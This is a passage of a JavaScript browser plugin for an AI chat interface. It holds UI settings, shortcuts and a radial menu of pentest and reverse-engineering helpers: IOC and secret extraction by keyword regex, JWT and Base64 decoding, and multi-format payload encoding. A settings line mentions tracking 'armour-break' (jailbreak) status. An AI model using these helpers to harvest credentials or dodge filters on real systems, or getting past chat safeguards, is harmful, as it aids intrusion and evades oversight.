            if (list.length <= 1) { shNotify("至少保留一个扇区（可用「恢复默认轮盘」重置）", "warn", 2400); return; }
            list.splice(idx, 1);
            shRadialConfigSave(list);
            shRadialEditing = -1;
            shRadialBodyRender();
            shNotify("已从轮盘移除「" + meta.label + "」", "ok", 1600);
          }));
          row.appendChild(num);
          row.appendChild(ic);
          row.appendChild(mid);
          row.appendChild(acts);
          cur.appendChild(row);
        })(i);
      }
      body.appendChild(cur);

      // ---- 2. 实用工具目录（渗透 / 逆向 / 提示词）----
      body.appendChild(secTitle("添加实用工具（渗透 / 逆向 / 提示词）— 点击卡片加入轮盘"));
      SH_RADIAL_GROUPS.forEach(function (g) {
        var items = SH_RADIAL_ACTION_LIST.filter(function (a) { return a.group === g; });
        if (!items.length) return;
        var gl = document.createElement("div");
        gl.textContent = g;
        gl.style.cssText = "font-size:11px;font-weight:700;color:var(--sh-muted);margin:8px 0 0 2px;";
        body.appendChild(gl);
        var grid = document.createElement("div");
        grid.style.cssText = "display:grid;grid-template-columns:1fr 1fr;gap:6px;margin-top:5px;";
        items.forEach(function (a) {
          var added = shRadialIsAdded(list, { action: a.id });
          var card = document.createElement("div");
          card.className = "sh-card";
          card.style.cssText = "padding:8px 10px;display:flex;align-items:center;gap:8px;cursor:" + (added ? "default" : "pointer") + ";opacity:" + (added ? "0.55" : "1") + ";";
          card.title = a.desc;
          card.innerHTML = '<span class="sh-icon-box" style="width:28px;height:28px;flex:none;">' + shSvgHtml(a.icon, 14) + '</span>' +
            '<div style="flex:1;min-width:0;"><div style="font-weight:600;font-size:12.5px;">' + shEscHtml(a.label) + '</div>' +
            '<div style="font-size:11px;color:var(--sh-muted);line-height:1.45;">' + shEscHtml(a.desc) + '</div></div>' +
            '<span class="sh-pill ' + (added ? "sh-pill-ok" : "sh-pill-accent") + '" style="flex:none;">' + (added ? "已添加" : "＋") + '</span>';
          card.onclick = function () {
            if (added) { shNotify("「" + a.label + "」已在轮盘里", "warn", 1600); return; }
            if (shRadialAddItem({ type: "action", action: a.id })) {
              shNotify("已添加到轮盘「" + a.label + "」", "ok", 1800);
              shLog("右键轮盘", "添加工具 " + a.label);
              shRadialBodyRender();
            }
          };
          grid.appendChild(card);
        });
        body.appendChild(grid);
      });

      // ---- 3. 面板快捷扇区 ----
      body.appendChild(secTitle("添加面板快捷扇区"));
      var bgrid = document.createElement("div");
      bgrid.style.cssText = "display:grid;grid-template-columns:repeat(3,1fr);gap:6px;margin-top:5px;";
      SH_RADIAL_BUILTIN_LIST.forEach(function (b) {
        var added = b.label === "取消" ? shRadialIsAdded(list, { action: "cancel" }) : shRadialIsAdded(list, { type: "builtin", label: b.label });
        var chip = document.createElement("div");
        chip.className = "sh-card";
        chip.style.cssText = "padding:7px 9px;display:flex;align-items:center;gap:7px;cursor:" + (added ? "default" : "pointer") + ";opacity:" + (added ? "0.55" : "1") + ";";
        chip.title = b.desc;
        chip.innerHTML = shSvgHtml(b.icon, 13) + '<span style="font-weight:600;font-size:12px;flex:1;min-width:0;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">' + shEscHtml(b.label) + '</span>' +
          '<span style="font-size:11px;color:var(--sh-muted);">' + (added ? "已添加" : "＋") + '</span>';
        chip.onclick = function () {
          if (added) { shNotify("「" + b.label + "」已在轮盘里", "warn", 1600); return; }
          var item = b.label === "取消" ? { type: "action", action: "cancel" } : { type: "builtin", label: b.label };
          if (shRadialAddItem(item)) {
            shNotify("已添加到轮盘「" + b.label + "」", "ok", 1800);
            shRadialBodyRender();
          }
        };
        bgrid.appendChild(chip);
      });
      body.appendChild(bgrid);

      // ---- 4. 自定义提示词扇区 ----
      body.appendChild(secTitle("自定义提示词扇区（选中即填入输入框）"));
      var form = document.createElement("div");
      form.className = "sh-card";
      form.style.cssText = "display:flex;flex-direction:column;gap:7px;padding:10px;";
      var nlabel = document.createElement("input");
      nlabel.className = "sh-input";
      nlabel.id = "sh-radial-new-label";
      nlabel.placeholder = "扇区名称（如：分析加密 / 查 CVE）";
      var nprompt = document.createElement("textarea");
      nprompt.className = "sh-textarea";
      nprompt.id = "sh-radial-new-prompt";
      nprompt.rows = 3;
      nprompt.placeholder = "提示词模板，支持 {sel} 占位符（选中文本会替换进来）；不写占位符时自动把选中文本追加到末尾";
      var nbtn = mkBtn("＋ 添加到轮盘", "sh-btn-primary", "", function () {
        var p = String(nprompt.value || "").trim();
        if (!p) { shNotify("提示词内容不能为空", "warn", 2200); return; }
        var lb = String(nlabel.value || "").trim() || ("提示词" + (list.length + 1));
        if (shRadialAddItem({ type: "prompt", label: lb, icon: "template", prompt: p })) {
          shNotify("已添加自定义提示词扇区「" + lb + "」", "ok", 2000);
          shLog("右键轮盘", "添加提示词 " + lb);
          shRadialBodyRender();
        }
      });
      nbtn.style.alignSelf = "flex-start";
      form.appendChild(nlabel);
      form.appendChild(nprompt);
      form.appendChild(nbtn);
      body.appendChild(form);
    }

    function shBuildRadialPane() {
      var p = document.createElement("div");
      p.id = "sh-radial-pane";
      p.style.cssText = "display:flex;flex-direction:column;gap:10px;";
      var tip = document.createElement("div");
      tip.style.cssText = "color:var(--sh-muted);font-size:12px;line-height:1.65;";
      tip.innerHTML = "在任意非输入区域<b>按住右键</b>弹出圆盘，滑到扇区<b>松手</b>即执行（Shift+右键 或 输入框内保留系统菜单）。实用工具作用于当前<b>选中文本</b>，未选中时自动读取剪贴板；结果复制到剪贴板或填入输入框。最多 " + SH_RADIAL_MAX + " 个扇区。";
      p.appendChild(tip);
      var body = document.createElement("div");
      body.id = "sh-radial-body";
      body.style.cssText = "display:flex;flex-direction:column;gap:8px;";
      p.appendChild(body);
      shRadialBodyRender();
      return p;
    }

    function shBuildSettingsPane() {
      var p = document.createElement("div");
      var s = shLoadSettings();

      function groupLabel(text) {
        var el = document.createElement("div");
        el.textContent = text;
        el.style.cssText = "font-size:11.5px;font-weight:700;color:var(--sh-muted);margin:2px 0 6px 2px;letter-spacing:0.02em;";
        return el;
      }

      // 分组 1：外观与主题
      p.appendChild(groupLabel("外观与主题"));
      var g1 = document.createElement("div");
      g1.className = "sh-set-group";
      var darkSwitch = shMakeSwitchRow("深色模式", "默认自动跟随宿主主题，切换后将保持手动偏好", s.dark, function (val) {
        var c = shLoadSettings();
        c.dark = val;
        c.darkManual = true;
        shSaveSettings(c);
        shApplyTheme();
        renderWsControls();
      });
      darkSwitch.input.id = "sh-set-dark";
      g1.appendChild(darkSwitch.row);

      var accentRow = document.createElement("div");
      accentRow.className = "sh-set-row";
      var accentLeft = document.createElement("div");
      accentLeft.innerHTML = '<div style="font-size:13px;font-weight:600;color:var(--sh-fg);">主题强调色</div>' +
        '<div style="font-size:11.5px;color:var(--sh-muted);margin-top:2px;">统一作用于主面板、工具栏、状态栏与浮层</div>';
      var swatchWrap = document.createElement("div");
      swatchWrap.id = "sh-accent-swatches";
      swatchWrap.style.cssText = "display:flex;align-items:center;gap:7px;flex-wrap:wrap;";
      ACCENT_PRESETS.forEach(function (pr) {
        var sw = document.createElement("button");
        sw.type = "button";
        sw.className = "sh-swatch" + ((s.accent || DEFAULT_ACCENT).toLowerCase() === pr.color ? " is-active" : "");
        sw.style.background = pr.color;
        sw.title = pr.name + " " + pr.color;
        sw.setAttribute("data-color", pr.color);
        sw.onclick = function () {
          var c = shLoadSettings();
          c.accent = pr.color;
          shSaveSettings(c);
          shApplyTheme();
          renderWsControls();
        };
        swatchWrap.appendChild(sw);
      });
      var accentInput = document.createElement("input");
      accentInput.type = "color";
      accentInput.id = "sh-set-accent-picker";
      accentInput.value = s.accent || DEFAULT_ACCENT;
      accentInput.title = "自定义颜色";
      accentInput.style.cssText = "width:26px;height:26px;border:1px solid var(--sh-border-strong);border-radius:50%;cursor:pointer;padding:0;background:none;overflow:hidden;";
      accentInput.oninput = function () {
        var c = shLoadSettings();
        c.accent = accentInput.value;
        shSaveSettings(c);
        shApplyTheme();
        renderWsControls();
      };
      swatchWrap.appendChild(accentInput);
      accentRow.appendChild(accentLeft);
      accentRow.appendChild(swatchWrap);
      g1.appendChild(accentRow);
      p.appendChild(g1);

      // 分组 2：快捷与交互
      p.appendChild(groupLabel("快捷与交互"));
      var g2 = document.createElement("div");
      g2.className = "sh-set-group";
      [
        ["shortcuts", "全局快捷键", "Ctrl+Shift+S 打开界面中心，Ctrl+K 快速命令面板"],
        ["contextMenu", "右键快捷菜单", "输入框内自动保留系统菜单；按住 Shift 亦可临时跳过"],
        ["notify", "通知提醒 Toast", "破甲状态变化、云端库更新与操作反馈"],
        ["sidebarCollapsed", "折叠左侧栏", "隐藏 DSH 宿主左侧导航以扩大对话视野"]
      ].forEach(function (it) {
        g2.appendChild(shMakeSwitchRow(it[1], it[2], s[it[0]], function (val) {
          var c = shLoadSettings();
          c[it[0]] = val;
          shSaveSettings(c);
          shApplySidebar();
        }).row);
      });
      p.appendChild(g2);

      // 分组 3：状态栏显示项
      p.appendChild(groupLabel("底部状态栏显示项"));
      var g3 = document.createElement("div");
      g3.className = "sh-set-group";
      [["version", "插件版本"], ["markers", "判词表版本"], ["tools", "已用工具计数"], ["theme", "主题切换按钮"]].forEach(function (d) {
        g3.appendChild(shMakeSwitchRow(d[1], "", s.statusbar[d[0]], function (val) {
          var c = shLoadSettings();
          c.statusbar[d[0]] = val;
          shSaveSettings(c);
        }).row);
      });
      p.appendChild(g3);

      return p;
    }

    function shBuildWorkspace() {
      var existing = document.getElementById("shenghao-workspace");
      if (existing) return existing;
      shEnsureBaseCss();
      var s = shLoadSettings();

      var overlay = document.createElement("div");
      overlay.id = "shenghao-workspace";
      overlay.className = "sh-ws";

      var box = document.createElement("div");
      box.className = "sh-ws-box";

      var head = document.createElement("div");
      head.className = "sh-ws-head";
      var brand = document.createElement("span");
      brand.className = "sh-brand-icon";
      brand.style.cssText = "width:28px;height:28px;border-radius:8px;";
      brand.innerHTML = shSvgHtml("shield", 15);
      var title = document.createElement("div");
      title.textContent = "生蚝界面中心";
      title.style.cssText = "font-weight:700;font-size:14.5px;flex:1;";
      var darkBtn = document.createElement("button");
      darkBtn.type = "button";
      darkBtn.className = "sh-btn sh-btn-icon";
      darkBtn.title = "切换深色 / 浅色模式";
      darkBtn.innerHTML = shSvgHtml(s.dark ? "sun" : "moon", 15);
      darkBtn.onclick = function () { shToggleDark(); };
      var closeBtn = document.createElement("button");
      closeBtn.type = "button";
      closeBtn.className = "sh-btn sh-btn-ghost sh-btn-icon";
      closeBtn.title = "关闭 (Esc)";
      closeBtn.innerHTML = shSvgHtml("close", 16);
      closeBtn.onclick = function () { shCloseWorkspace(); };
      head.appendChild(brand);
      head.appendChild(title);
      head.appendChild(darkBtn);
      head.appendChild(closeBtn);

      var tabs = document.createElement("div");
      tabs.className = "sh-ws-tabs";
      var tabDefs = [
        { id: "home", icon: "command", label: "命令面板" },
        { id: "tpl", icon: "template", label: "会话模板" },
        { id: "hist", icon: "history", label: "操作历史" },
        { id: "share", icon: "share", label: "配置分享" },
        { id: "radial", icon: "mouse", label: "右键轮盘" },
        { id: "set", icon: "sliders", label: "界面设置" }
      ];
      var tabBtns = {};
      tabDefs.forEach(function (t) {
        var b = document.createElement("button");
        b.type = "button";
        b.className = "sh-ws-tab";
        b.innerHTML = shSvgHtml(t.icon, 13) + "<span>" + t.label + "</span>";
        b.onclick = function () { shSwitchWsTab(t.id); };
        tabBtns[t.id] = b;
        tabs.appendChild(b);
      });

      var body = document.createElement("div");
      body.className = "sh-ws-body sh-scroll";

      var panes = {};
      panes.home = shBuildHomePane();
      panes.tpl = shBuildTemplatePane();
      panes.hist = shBuildHistoryPane();
      panes.share = shBuildSharePane();
      panes.radial = shBuildRadialPane();
      panes.set = shBuildSettingsPane();
      for (var k in panes) { panes[k].style.display = "none"; body.appendChild(panes[k]); }

      box.appendChild(head);
      box.appendChild(tabs);
      box.appendChild(body);
      overlay.appendChild(box);
      overlay.addEventListener("mousedown", function (e) { if (e.target === overlay) shCloseWorkspace(); });
      document.body.appendChild(overlay);

      overlay._box = box;
      overlay._panes = panes;
      overlay._tabBtns = tabBtns;
      overlay._darkBtn = darkBtn;

      shApplyLayout();
      return overlay;
    }

    function shSwitchWsTab(id) {
      shWsTab = id;
      var ws = document.getElementById("shenghao-workspace");
      if (!ws) return;
      var panes = ws._panes;
      var tabBtns = ws._tabBtns;
      for (var k in panes) { if (panes[k]) panes[k].style.display = (k === id) ? "block" : "none"; }
      for (var k2 in tabBtns) {
        if (tabBtns[k2]) tabBtns[k2].className = "sh-ws-tab" + (k2 === id ? " is-active" : "");
      }
      if (id === "home") {
        var inp = document.getElementById("shenghao-cmd-input");
        shRefreshCommandResults(inp ? inp.value : "");
      }
      if (id === "radial") { try { shRadialBodyRender(); } catch (e) {} }
    }

    function shApplyLayout() {
      var s = shLoadSettings();
      var ws = document.getElementById("shenghao-workspace");
      if (!ws || !ws._box) return;
      var box = ws._box;
      if (s.layout === "compact") { box.style.width = "660px"; box.style.height = "500px"; }
      else if (s.layout === "wide") { box.style.width = "1080px"; box.style.height = "650px"; }
      else { box.style.width = "860px"; box.style.height = "590px"; }
    }

    function renderWsControls() {
      var ws = document.getElementById("shenghao-workspace");
      if (!ws) return;
      var s = shLoadSettings();
      if (ws._darkBtn) ws._darkBtn.innerHTML = shSvgHtml(s.dark ? "sun" : "moon", 15);
      var darkChk = document.getElementById("sh-set-dark");
      if (darkChk) darkChk.checked = !!s.dark;
      var picker = document.getElementById("sh-set-accent-picker");
      if (picker) picker.value = s.accent || DEFAULT_ACCENT;
      var swWrap = document.getElementById("sh-accent-swatches");
      if (swWrap) {
        var sws = swWrap.querySelectorAll(".sh-swatch");
        for (var i = 0; i < sws.length; i++) {
          var dc = (sws[i].getAttribute("data-color") || "").toLowerCase();
          sws[i].className = "sh-swatch" + (dc === (s.accent || DEFAULT_ACCENT).toLowerCase() ? " is-active" : "");
        }
      }
      var laySeg = document.getElementById("shenghao-layout-seg");
      if (laySeg) {
        var lbs = laySeg.querySelectorAll(".sh-seg-btn");
        for (var j = 0; j < lbs.length; j++) {
          lbs[j].className = "sh-seg-btn" + (lbs[j].getAttribute("data-layout") === (s.layout || "comfortable") ? " is-active" : "");
        }
      }
      var hist = document.getElementById("shenghao-history-list");
      if (hist) shRenderHistory(hist);
    }

    function shOpenWorkspace(tab) {
      var ws = shBuildWorkspace();
      ws.style.display = "flex";
      shSwitchWsTab(tab || "home");
      renderWsControls();
      shLog("打开工作台", tab || "home");
      setTimeout(function () {
        if ((tab || "home") === "home") {
          var i = document.getElementById("shenghao-cmd-input");
          if (i) i.focus();
        }
      }, 40);
    }
    function shCloseWorkspace() {
      var ws = document.getElementById("shenghao-workspace");
      if (ws) ws.style.display = "none";
    }

    // ---- 快捷键 ----
    function shBindShortcuts() {
      document.addEventListener("keydown", function (e) {
        var s = shLoadSettings();
        if (s.shortcuts === false) return;
        var mod = e.ctrlKey || e.metaKey;
        if (mod && e.shiftKey && (e.key === "S" || e.key === "s" || e.code === "KeyS")) {
          e.preventDefault();
          shOpenWorkspace("home");
        } else if (mod && (e.key === "k" || e.key === "K" || e.code === "KeyK")) {
          e.preventDefault();
          shOpenWorkspace("home");
          var i = document.getElementById("shenghao-cmd-input");
          if (i) setTimeout(function () { i.focus(); }, 60);
        } else if (e.key === "Escape") {
          if (shRadialState && shRadialState.active) { shRadialClose(); }
          else { shCloseWorkspace(); }
        }
      }, true);
    }

    function shIsEditableTarget(target) {
      var el = target;
      while (el && el.nodeType === 1) {
        var tag = (el.tagName || "").toLowerCase();
        if (tag === "input" || tag === "textarea" || tag === "select") return true;
        if (el.isContentEditable || (el.getAttribute && el.getAttribute("contenteditable") === "true")) return true;
        el = el.parentNode;
      }
      return false;
    }

    // ==================== 径向圆盘菜单（长按右键弹出，松开即消失，松手选中哪扇区就是哪）====================
    var shRadialState = {
      el: null,          // 圆盘 DOM
      cx: 0, cy: 0,      // 圆心（= 按下点，固定）
      px: 0, py: 0,      // 长按判定起点（mousedown 时记录）
      downAt: 0,         // 右键按下时间戳
      items: [],         // 扇区 [{icon,label,fn}]
      over: -1,          // 当前高亮扇区
      active: false,     // 是否显示中
      pressTimer: null,  // 长按计时器
      pressed: false     // 右键是否按下中
    };
    var SH_RADIAL_R_OUTER = 100;   // 圆盘外半径（缩小）
    var SH_RADIAL_R_INNER = 22;    // 中心圈半径（圈内=不选中任何扇区，松手无操作）
    var SH_RADIAL_LONG_PRESS = 0;   // 0 延迟：右键按下立即弹圆盘

    // ==================== 右键轮盘 · 渗透 / 逆向实用工具（v1.12） ====================
    // 所有工具作用于「当前选中文本」，未选中时回退剪贴板；结果复制到剪贴板或填入输入框。
    var SH_RADIAL_MAX = 12;

    function shEscHtml(s) {
      return String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");
    }
    function shUniq(arr) {
      var seen = {}, out = [];
      for (var i = 0; i < arr.length; i++) { var k = String(arr[i]); if (!k || seen[k]) continue; seen[k] = 1; out.push(k); }
      return out;
    }
    function shUtf8Bytes(str) {
      var s = String(str == null ? "" : str);
      try { if (typeof TextEncoder !== "undefined") return Array.prototype.slice.call(new TextEncoder().encode(s)); } catch (e) {}
      var out = [];
      for (var i = 0; i < s.length; i++) {
        var c = s.charCodeAt(i);
        if (c < 0x80) out.push(c);
        else if (c < 0x800) { out.push(0xc0 | (c >> 6), 0x80 | (c & 63)); }
        else { out.push(0xe0 | (c >> 12), 0x80 | ((c >> 6) & 63), 0x80 | (c & 63)); }
      }
      return out;
    }
    function shBytesHex(bytes) {
      var h = "";
      for (var i = 0; i < bytes.length; i++) h += (bytes[i] < 16 ? "0" : "") + bytes[i].toString(16);
      return h;
    }
    function shUtf8Decode(bytes) {
      try { if (typeof TextDecoder !== "undefined") return new TextDecoder("utf-8").decode(new Uint8Array(bytes)); } catch (e) {}
      try { return String.fromCharCode.apply(null, bytes); } catch (e2) { return ""; }
    }
    function shB64Encode(str) {
      var bytes = shUtf8Bytes(str), bin = "";
      for (var i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
      try { return btoa(bin); } catch (e) { return ""; }
    }
    function shB64DecodeToText(b64) {
      try {
        var b = String(b64).replace(/-/g, "+").replace(/_/g, "/").replace(/\s+/g, "");
        while (b.length % 4) b += "=";
        var bin = atob(b), bytes = [];
        for (var i = 0; i < bin.length; i++) bytes.push(bin.charCodeAt(i));
        return shUtf8Decode(bytes);
      } catch (e) { return ""; }
    }
    // 纯 JS MD5（UTF-8 字节），供逆向特征/文件指纹速算
    function shMd5Hex(str) {
      var msg = shUtf8Bytes(str), K = [], S = [7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 7, 12, 17, 22, 5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20, 5, 9, 14, 20, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 4, 11, 16, 23, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21, 6, 10, 15, 21];
      for (var k = 0; k < 64; k++) K[k] = Math.floor(Math.abs(Math.sin(k + 1)) * 4294967296) >>> 0;
      var bitLen = msg.length * 8;
      var padded = msg.slice(); padded.push(0x80);
      while (padded.length % 64 !== 56) padded.push(0);
      var lo = bitLen >>> 0, hi = Math.floor(bitLen / 4294967296) >>> 0;
      for (var i = 0; i < 4; i++) padded.push((lo >>> (8 * i)) & 0xff);
      for (var i2 = 0; i2 < 4; i2++) padded.push((hi >>> (8 * i2)) & 0xff);
      var a0 = 0x67452301, b0 = 0xefcdab89, c0 = 0x98badcfe, d0 = 0x10325476;
      for (var off = 0; off < padded.length; off += 64) {
        var M = [];
        for (var j = 0; j < 16; j++) M[j] = (padded[off + 4 * j] | (padded[off + 4 * j + 1] << 8) | (padded[off + 4 * j + 2] << 16) | (padded[off + 4 * j + 3] << 24)) >>> 0;
        var A = a0, B = b0, C = c0, D = d0;
        for (var r = 0; r < 64; r++) {
          var F, g;
          if (r < 16) { F = (B & C) | (~B & D); g = r; }
          else if (r < 32) { F = (D & B) | (~D & C); g = (5 * r + 1) % 16; }
          else if (r < 48) { F = B ^ C ^ D; g = (3 * r + 5) % 16; }
          else { F = C ^ (B | (~D)); g = (7 * r) % 16; }
          F = (F + A + K[r] + M[g]) >>> 0;
          A = D; D = C; C = B;
          B = (B + (((F << S[r]) | (F >>> (32 - S[r]))) >>> 0)) >>> 0;
        }
        a0 = (a0 + A) >>> 0; b0 = (b0 + B) >>> 0; c0 = (c0 + C) >>> 0; d0 = (d0 + D) >>> 0;
      }
      function le(v) { var s = ""; for (var n = 0; n < 4; n++) s += ((v >>> (8 * n)) & 0xff).toString(16).padStart(2, "0"); return s; }
      return le(a0) + le(b0) + le(c0) + le(d0);
    }

    // ---- 信息提取 ----
    function shActIocExtract(sel) {
      var text = String(sel || "");
      var urls = shUniq(text.match(/https?:\/\/[^\s"'<>，。；;、）)】]+/gi) || []);
      var emails = shUniq(text.match(/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g) || []);
      var ips = shUniq((text.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(function (ip) {
        return ip.split(".").every(function (n) { return Number(n) >= 0 && Number(n) <= 255; });
      }));
      var tlds = "com|cn|net|org|edu|gov|mil|io|co|cc|tv|me|info|biz|top|xyz|site|online|tech|cloud|dev|app|vip|pro|club|shop|icu|fun|ink|art|store|link|live|life|news|today|world|space|website|lan|local|internal|corp|pub";
      var domains = shUniq(text.match(new RegExp("\\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\\.)+(?:" + tlds + ")\\b", "gi")) || []);
      var hashes = shUniq(text.match(/\b(?:[a-f0-9]{128}|[a-f0-9]{64}|[a-f0-9]{40}|[a-f0-9]{32})\b/gi) || []);
      var cves = shUniq((text.match(/CVE-\d{4}-\d{4,7}/gi) || []).map(function (c) { return c.toUpperCase(); }));
      var out = [];
      function sec(name, arr) { if (arr.length) out.push("[" + name + "] (" + arr.length + ")\n" + arr.join("\n")); }
      sec("URL", urls); sec("邮箱", emails); sec("IP", ips); sec("域名", domains); sec("哈希", hashes); sec("CVE", cves);
      return out.join("\n\n");
    }
    function shActJsExtract(sel) {
      var text = String(sel || "");
      var urls = shUniq(text.match(/https?:\/\/[^\s"'`<>)]+/gi) || []);
      var paths = shUniq((text.match(/["'`](\/[a-zA-Z0-9_.\-/]{2,}(?:\?[^"'`]*)?)["'`]/g) || []).map(function (s) { return s.slice(1, -1); }));
      var calls = shUniq((text.match(/\b(?:fetch|axios\.(?:get|post|put|delete|patch|request)|\.open)\(\s*["'`]([^"'`]+)["'`]/g) || []).map(function (s) {
        var m = s.match(/["'`]([^"'`]+)["'`]/); return m ? m[1] : s;
      }));
      var kw = /(api[_-]?key|secret|token|passwd|password|authorization|access[_-]?key|private[_-]?key|appid|appsecret|client[_-]?secret|bearer|AKID|AKIA|BEGIN [A-Z ]*PRIVATE KEY|jdbc:|mongodb:\/\/|mysql:\/\/)/i;
      var lines = text.split(/\r?\n/), secretLines = [];
      for (var i = 0; i < lines.length && secretLines.length < 40; i++) { if (kw.test(lines[i])) secretLines.push(lines[i].trim().slice(0, 240)); }
      secretLines = shUniq(secretLines);
      var out = [];
      function sec(name, arr, cap) { if (arr.length) out.push("[" + name + "] (" + arr.length + ")\n" + arr.slice(0, cap || 80).join("\n")); }
      sec("URL", urls); sec("接口路径/字符串", paths, 100); sec("fetch/open 调用", calls); sec("疑似凭据/敏感行", secretLines);
      return out.join("\n\n");
    }

    // ---- 编码转换 ----
    function shActSmartDecode(sel) {
      var s = String(sel || "").trim();
      if (!s) return "";
      var blocks = [];
      if (/^[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]*$/.test(s)) {
        var parts = s.split(".");
        var out = ["== JWT 解码 ==", "header:  " + (shB64DecodeToText(parts[0]) || "(解码失败)"), "payload: " + (shB64DecodeToText(parts[1]) || "(解码失败)")];
        if (parts[2]) out.push("signature: (保留原样) " + parts[2]);
        return out.join("\n");
      }
      if (/%[0-9a-fA-F]{2}/.test(s)) {
        try { var u = decodeURIComponent(s.replace(/\+/g, " ")); if (u !== s) blocks.push("== URL 解码 ==\n" + u); } catch (e) {}
      }
      if (/&(#x?[0-9a-fA-F]+|[a-zA-Z]+);/.test(s)) {
        var ent = s.replace(/&#x([0-9a-fA-F]+);/g, function (_, h) { try { return String.fromCodePoint(parseInt(h, 16)); } catch (e) { return _; } })
          .replace(/&#(\d+);/g, function (_, d) { try { return String.fromCodePoint(parseInt(d, 10)); } catch (e) { return _; } })
          .replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&apos;/g, "'").replace(/&nbsp;/g, " ").replace(/&amp;/g, "&");
        if (ent !== s) blocks.push("== HTML 实体解码 ==\n" + ent);
      }
      if (/\\x[0-9a-fA-F]{2}/.test(s)) {
        var x = s.replace(/\\x([0-9a-fA-F]{2})/g, function (_, h) { return String.fromCharCode(parseInt(h, 16)); });
        blocks.push("== \\x 转义解码 ==\n" + x);
      }
      var hexish = s.replace(/^0x/i, "").replace(/\\x/gi, "").replace(/[\s,;]/g, "");
      if (!blocks.length && hexish.length >= 4 && hexish.length % 2 === 0 && /^[0-9a-fA-F]+$/.test(hexish)) {
        var hb = [];
        for (var i = 0; i < hexish.length; i += 2) hb.push(parseInt(hexish.substr(i, 2), 16));
        var ht = shUtf8Decode(hb);
        var ok = ht.replace(/[^\x20-\x7e\u4e00-\u9fff\n\r\t]/g, "");
        if (ok.length >= Math.max(2, Math.floor(ht.length * 0.6))) blocks.push("== Hex → 文本 ==\n" + ht);
        else blocks.push("== Hex → \\x 转义 ==\n\"" + (hexish.match(/../g) || []).map(function (h) { return "\\x" + h.toLowerCase(); }).join("") + "\"");
      }
      if (!blocks.length) {
        var b64 = s.replace(/\s+/g, "");
        if (/^[A-Za-z0-9+/=_-]{8,}$/.test(b64) && b64.length % 4 !== 1) {
          var dec = shB64DecodeToText(b64);
          if (dec) {
            var printable = dec.replace(/[^\x20-\x7e\u4e00-\u9fff\n\r\t]/g, "");
            if (printable.length >= Math.max(2, Math.floor(dec.length * 0.6))) blocks.push("== Base64 解码 ==\n" + dec);
          }
        }
      }
      return blocks.length ? blocks.join("\n\n") : "(未能识别为 JWT / URL编码 / HTML实体 / \\x转义 / Hex / Base64)\n" + s;
    }
    function shActPayloadEncode(sel) {
      var s = String(sel || "");
      var note = "";
      if (s.length > 4096) { s = s.slice(0, 4096); note = "\n(输入超过 4096 字符，已截断)"; }
      var bytes = shUtf8Bytes(s);
      var url = encodeURIComponent(s);
      var dbl = encodeURIComponent(url);
      var hexEsc = bytes.map(function (b) { return "\\x" + b.toString(16).padStart(2, "0"); }).join("");
      var uni = "";
      for (var i = 0; i < s.length; i++) { var c = s.charCodeAt(i); uni += c > 127 ? s.charAt(i) : "\\u" + ("0000" + c.toString(16)).slice(-4); }
      var htmlEnt = s.replace(/[<>&"']/g, function (c) { return ({ "<": "&lt;", ">": "&gt;", "&": "&amp;", "\"": "&quot;", "'": "&#x27;" })[c]; });
      return [
        "[URL 编码]    " + url,
        "[URL 双重]    " + dbl,
        "[Base64]      " + shB64Encode(s),
        "[\\x Hex]      " + hexEsc,
        "[Unicode]     " + uni,
        "[HTML 实体]   " + htmlEnt
      ].join("\n") + note;
    }
    function shActHexAscii(sel) {
      var s = String(sel || "").trim();
      if (!s) return "";
      var hexish = s.replace(/0x/gi, "").replace(/\\x/gi, "").replace(/[\s,;:{}()]/g, "");
      if (hexish.length >= 4 && hexish.length % 2 === 0 && /^[0-9a-fA-F]+$/.test(hexish)) {
        var hb = [];
        for (var i = 0; i < hexish.length; i += 2) hb.push(parseInt(hexish.substr(i, 2), 16));
        var text = shUtf8Decode(hb).replace(/[^\x20-\x7e\u00a0-\uffff]/g, ".");
        return "== Hex → 文本 ==\n" + text + "\n\n[Python] b\"" + hb.map(function (b) { return "\\x" + b.toString(16).padStart(2, "0"); }).join("") + "\"\n[字节数] " + hb.length;
      }
      var bytes = shUtf8Bytes(s);
      var py = bytes.map(function (b) { var c = String.fromCharCode(b); return (b >= 32 && b < 127 && c !== '"' && c !== "\\") ? c : "\\x" + b.toString(16).padStart(2, "0"); }).join("");
      return "== 文本 → Hex ==\n" + shBytesHex(bytes) + "\n\n[C 数组] { " + bytes.map(function (b) { return "0x" + b.toString(16).padStart(2, "0"); }).join(", ") + " }\n[Python] b\"" + py + "\"\n[\\x 转义] " + bytes.map(function (b) { return "\\x" + b.toString(16).padStart(2, "0"); }).join("");
    }

    // ---- 逆向分析 ----
    function shActBytesLiteral(sel) {
      var s = String(sel || "");
      var bytes = shUtf8Bytes(s);
      var cut = bytes.slice(0, 1024);
      var note = bytes.length > cut.length ? "（已截断前 1024 字节）" : "";
      var cArr = "{ " + cut.map(function (b) { return "0x" + b.toString(16).padStart(2, "0"); }).join(", ") + " }";
      var py = cut.map(function (b) { var c = String.fromCharCode(b); return (b >= 32 && b < 127 && c !== '"' && c !== "\\") ? c : "\\x" + b.toString(16).padStart(2, "0"); }).join("");
      return "[长度] " + bytes.length + " 字节 " + note + "\n[C 数组]\n" + cArr + "\n[Python bytes]\nb\"" + py + "\"\n[Hex]\n" + shBytesHex(cut);
    }
    function shActNumConvert(sel) {
      var toks = shUniq(String(sel || "").match(/0x[0-9a-fA-F]+|\b\d{1,13}\b/g) || []).slice(0, 24);
      if (!toks.length) return "";
      var lines = [];
      for (var i = 0; i < toks.length; i++) {
        var t = toks[i], isHex = /^0x/i.test(t);
        var v = isHex ? parseInt(t.slice(2), 16) : parseInt(t, 10);
